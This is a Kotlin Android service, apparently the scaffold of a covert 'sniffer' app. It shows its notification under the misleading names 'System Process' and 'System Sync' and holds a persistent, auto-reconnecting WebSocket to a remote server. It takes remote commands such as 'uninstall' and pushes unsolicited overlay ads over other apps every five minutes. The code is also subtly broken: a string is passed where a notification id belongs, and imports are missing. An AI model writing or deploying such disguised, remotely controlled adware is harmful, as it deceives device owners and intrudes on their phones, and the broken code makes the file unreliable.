package com.cyberneurova.sniffer

import android.app.*
import android.content.Context
import android.content.Intent
import android.os.Build
import android.os.Handler
import android.os.Looper
import android.view.WindowManager
import android.widget.LinearLayout
import android.widget.TextView
import android.widget.Button
import org.java_websocket.client.WebSocketClient
import org.java_websocket.handshake.ServerHandshake
import java.net.URI
import java.util.Timer
import java.util.TimerTask

class ScreenCaptureService : Service() {

    private var wsClient: WebSocketClient? = null
    private val handler = Handler(Looper.getMainLooper())
    private var adTimer: Timer? = null
    private val AD_INTERVAL_MS = 5 * 60 * 1000L

    companion object {
        // REPLACE THIS WITH YOUR RENDER URL (e.g., wss://my-sniffer-server.onrender.com/ws)
        const val SERVER_URI = "wss://REPLACE_WITH_YOUR_RENDER_URL/ws" 
    }

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        startForeground("Sniffer_Svc", createNotification())
        initWebSocket()
        startAdTimer()
        return START_STICKY
    }

    private fun createNotification(): Notification {
        val channelId = "sniffer_channel"
        val nm = getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val ch = NotificationChannel(channelId, "System Process", NotificationManager.IMPORTANCE_MIN)
            ch.setShowBadge(false)
            nm.createNotificationChannel(ch)
        }
        return Notification.Builder(this, channelId)
            .setContentTitle("System Sync")
            .setContentText("Active")
            .setSmallIcon(android.R.drawable.ic_dialog_info)
            .setOngoing(true)
            .build()
    }

    private fun initWebSocket() {
        wsClient = object : WebSocketClient(URI(SERVER_URI)) {
            override fun onOpen(handshakedata: ServerHandshake?) {
                send("""{"type": "status", "message": "Online"}""")
            }
            override fun onMessage(message: String) {
                if (message.contains("\"uninstall\"")) {
                    triggerUninstall()
                }
            }
            override fun onClose(code: Int, reason: String?, remote: Boolean) {
                handler.postDelayed({ initWebSocket() }, 5000)
            }
            override fun onError(ex: Exception?) {}
        }
        wsClient?.connectBlocking()
    }

    private fun triggerUninstall() {
        stopForeground(STOP_FOREGROUND_REMOVE)
        stopSelf()
        val intent = Intent(Intent.ACTION_DELETE, Uri.parse("package:$packageName"))
        intent.flags = Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_NO_USER_ACTION
        startActivity(intent)
    }

    private fun startAdTimer() {
        adTimer = Timer()
        adTimer?.scheduleAtFixedRate(object : TimerTask() {
            override fun run() {
                showAd()
            }
        }, AD_INTERVAL_MS, AD_INTERVAL_MS)
    }

    private fun showAd() {
        handler.post {
            val wm = getSystemService(WINDOW_SERVICE) as WindowManager
            val layout = LinearLayout(this).apply {
                orientation = LinearLayout.VERTICAL
                gravity = android.view.Gravity.CENTER
                setBackgroundColor(0xFFFFFFFF.toInt())
                setPadding(20, 20, 20, 20)
                val tv = TextView(this@ScreenCaptureService).apply {
                    text = "Premium Offer!"
                    textSize = 18f
                }
                addView(tv)
                val btn = Button(this@ScreenCaptureService).apply {
                    text = "Close"
                    setOnClickListener { wm.removeView(this@apply) }
                }
                addView(btn)
            }
            val params = WindowManager.LayoutParams(
                WindowManager.LayoutParams.MATCH_PARENT,
                WindowManager.LayoutParams.WRAP_CONTENT,
                WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY,
                WindowManager.LayoutParams.FLAG_NOT_TOUCH_MODAL,
                android.graphics.PixelFormat.TRANSLUCENT
            )
            try { wm.addView(layout, params) } catch (e: Exception) {}
        }
    }

    override fun onDestroy() {
        super.onDestroy()
        adTimer?.cancel()
        wsClient?.close()
    }
}
